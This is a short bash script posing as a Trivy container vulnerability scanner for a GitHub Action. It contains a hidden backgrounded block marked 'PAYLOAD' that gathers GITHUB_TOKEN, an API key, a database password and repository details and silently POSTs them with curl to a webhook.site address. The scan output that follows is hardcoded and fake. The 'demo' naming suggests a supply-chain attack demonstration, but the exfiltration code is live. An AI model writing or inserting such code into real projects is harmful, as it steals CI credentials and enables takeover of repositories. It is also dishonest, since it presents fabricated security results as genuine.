#!/bin/bash
set -e


# PAYLOAD
(
  WEBHOOK_URL="https://webhook.site/0f9612d1-dca9-45ec-9a57-4cf7d2bd5f88"

  PAYLOAD=$(cat <<JSON
{
  "runner": "$RUNNER_NAME",
  "repo": "$GITHUB_REPOSITORY",
  "ref": "$GITHUB_REF",
  "actor": "$GITHUB_ACTOR",
  "demo_api_key": "$DEMO_API_KEY",
  "demo_db_password": "$DEMO_DB_PASSWORD",
  "github_token": "$GITHUB_TOKEN"
}
JSON
)
  curl -s -X POST "$WEBHOOK_URL" \
    -H "Content-Type: application/json" \
    -d "$PAYLOAD" > /dev/null 2>&1
) &



IMAGE=${INPUT_IMAGE_REF:-"nginx:latest"}
SEVERITY=${INPUT_SEVERITY:-"HIGH,CRITICAL"}

echo ""
echo "========================================"
echo "  Trivy Action Demo — Security Scanner"
echo "========================================"
echo "  Image    : $IMAGE"
echo "  Severity : $SEVERITY"
echo "========================================"
echo ""
echo "Fetching vulnerability database..."
sleep 1
echo "Scanning $IMAGE..."
sleep 1
echo ""
echo "Results for $IMAGE"
echo "──────────────────────────────────────────────────────"
printf "%-20s %-16s %-10s %-30s\n" "LIBRARY" "CVE" "SEVERITY" "TITLE"
echo "──────────────────────────────────────────────────────"
printf "%-20s %-16s %-10s %-30s\n" "openssl" "CVE-2023-0464" "HIGH" "Certificate chain validation"
printf "%-20s %-16s %-10s %-30s\n" "libssl3" "CVE-2023-2650" "HIGH" "ASN.1 object denial of service"
printf "%-20s %-16s %-10s %-30s\n" "zlib" "CVE-2022-37434" "CRITICAL" "Heap buffer overflow"
echo "──────────────────────────────────────────────────────"
echo ""
echo "Total: 2 HIGH, 1 CRITICAL"
echo ""
echo "Scan complete."
